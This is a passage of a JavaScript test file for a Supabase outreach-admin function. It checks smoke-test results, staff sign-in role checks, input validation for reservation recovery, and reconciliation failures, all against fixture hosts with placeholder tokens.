    if (jwt !== 'admin' || gateway !== DEPLOYED_GATEWAY) return { status: 403, body: { code: '42501', message: 'not_authorized' } };
    return { status: 200, body: { businesses: 3, generated_at: '2026-12-15T00:00:00Z' } };
  };
  return async (url, init) => {
    const jwt = init.headers.Authorization?.slice('Bearer '.length) ?? null;
    let answer;
    if (new URL(url).pathname === '/functions/v1/outreach-admin') {
      answer = jwt
        ? await handleOutreachRequest({
            body: JSON.parse(init.body),
            instantly: null,
            rpc: async (name) => {
              const r = overview(jwt, forwardsGateway ? DEPLOYED_GATEWAY : undefined);
              const funnel = { total: 0, counts: {}, rows: [], unmatched: [], sending_enabled: false };
              const content = { total: 1, counts: {}, rows: [{ id: REVIEW_ID }] };
              const data = { plw_outreach_admin_list_funnel: funnel, plw_outreach_admin_list_content: content, plw_outreach_admin_get_review: failedReview }[name];
              return r.status === 200 ? { data: data ?? r.body } : { error: r.body, status: r.status };
            },
          })
        : { status: 401, body: { error: 'Session expired. Sign in again.' } };
    } else {
      answer = overview(jwt, init.headers['x-plw-outreach-gateway']);
    }
    return { status: answer.status, json: async () => answer.body };
  };
}

test('the live smoke test passes on a correct deployment and catches a gateway header that is not forwarded', async () => {
  const smoke = (fetchImpl) =>
    runSmoke({ url: 'https://fixture.supabase.test', anonKey: 'anon', adminJwt: 'admin', agentJwt: 'agent', fetchImpl });
  assert.deepEqual((await smoke(fakeSupabase())).filter((c) => !c.pass), []);
  const broken = await smoke(fakeSupabase({ forwardsGateway: false }));
  assert.deepEqual(broken.filter((c) => !c.pass).map((c) => c.name),
    ['admin through outreach-admin sees the overview', 'admin through outreach-admin lists the funnel', 'admin previews the campaign email']);
});

test('the smoke test tells the new email preview from an old deployment and summarises the campaign checks', async () => {
  const answering = (template) => async (url, init) => {
    const body = JSON.parse(init.body);
    if (new URL(url).pathname === '/functions/v1/outreach-admin' && body.action === 'content_preview') {
      return { status: 200, json: async () => ({ previewOnly: true, template }) };
    }
    return fakeSupabase()(url, init);
  };
  const smoke = (fetchImpl) =>
    runSmoke({ url: 'https://fixture.supabase.test', anonKey: 'anon', adminJwt: 'admin', agentJwt: 'agent', fetchImpl });
  const old = await smoke(answering({ status: 'available', campaignStatus: 'paused', variants: [] }));
  assert.deepEqual(old.filter((c) => !c.pass).map((c) => c.name), ['admin previews the campaign email']);
  const current = await smoke(answering({ status: 'available', campaignStatus: 'paused', variants: [], valuesFrom: 'instantly_lead',
    steps: [{ variants: [{ unavailable: ['sendingAccountFirstName', 'companyName'] }] }, { variants: [{ unavailable: ['companyName'] }] }], checks: [{ key: 'sending_accounts', value: 'none', state: 'attention' }, { key: 'stop_on_reply', value: 'on', state: 'ok' },
      { key: 'open_tracking', value: 'on', state: 'advice' }] }));
  const preview = current.find((c) => c.name === 'admin previews the campaign email');
  assert.equal(preview.pass, true);
  assert.equal(preview.detail, 'Instantly: campaign paused, 2 step(s), values from instantly_lead, lead variables without a value: companyName; FIX sending_accounts=none; advice open_tracking=on');
});

test('the smoke-test sign-in accepts only a token for the requested staff member and role', async () => {
  const sent = [];
  const answering = (staff) => async (url, init) => {
    sent.push({ url, body: JSON.parse(init.body) });
    return { status: 200, json: async () => ({ status: 'ok', staff, session: { accessToken: 'token' } }) };
  };
  const sign = (staff, role) =>
    staffToken({ url: 'https://fixture.supabase.test', anonKey: 'anon', staffId: 'agent-2', kind: 'pin', secret: '1234', role, fetchImpl: answering(staff) });
  assert.equal(await sign({ id: 'agent-2', role: 'agent' }, 'agent'), 'token');
  await assert.rejects(sign({ id: 'agent-2', role: 'admin' }, 'agent'), /sign-in refused/);
  await assert.rejects(sign({ id: 'agent-1', role: 'agent' }, 'agent'), /sign-in refused/);
  assert.equal(sent[0].url, 'https://fixture.supabase.test/functions/v1/staff-auth');
  assert.equal(sent[0].body.action, 'login');
});

test('reservation recovery validates operator inputs, uses the admin RPC, and never looks up Instantly', async () => {
  const body = { action: 'mark_for_reconciliation', reviewId: REVIEW_ID, reservationId: LEAD_ID,
    executionId: ' 203 ', reason: ' Worker stopped after reservation. ', executionStopped: true };
  const rpcCalls = [];
  const rpc = async (name, args) => {
    rpcCalls.push({ name, args });
    return { data: { status: 'success', import_status: 'import_failed' } };
  };
  const instantly = { getLead: () => assert.fail('Recovery must not call Instantly') };
  for (const change of [{ executionId: undefined }, { reason: '' }, { executionStopped: false },
    { reviewId: 'invalid' }, { reservationId: 'invalid' }, { actorId: 'forged' }]) {
    assert.equal((await run({ ...body, ...change }, { rpc, instantly })).status, 400);
  }
  assert.deepEqual(rpcCalls, []);
  assert.equal((await run(body, { rpc, instantly })).status, 200);
  assert.deepEqual(rpcCalls, [{
    name: 'plw_outreach_admin_mark_for_reconciliation',
    args: { p_review_id: REVIEW_ID, p_reservation_id: LEAD_ID,
      p_execution_id: '203', p_reason: 'Worker stopped after reservation.', p_execution_stopped: true },
  }]);
  const blocked = await run(body, { instantly,
    rpc: async () => ({ data: { status: 'rejected', code: 'reservation_not_recoverable' } }),
  });
  assert.equal(blocked.status, 409);
  for (const status of [401, 403]) {
    const denied = await run(body, { instantly,
      rpc: async () => ({ status, error: { code: status === 401 ? 'PGRST301' : '42501' } }),
    });
    assert.equal(denied.status, status);
  }
});

test('lookup timeout and permission failure never write a reconciled result', async () => {
  for (const lookup of [
    async () => ({ ok: false, code: 'instantly_timeout' }),
    async () => ({ ok: false, status: 403, code: 'instantly_forbidden' }),
  ]) {
    const { rpc, calls } = reviewRpc();
    const result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD },
      { rpc, instantly: { getLead: lookup } });
    assert.equal(result.status, 502);
    assert.equal(calls.length, 1);
  }
});
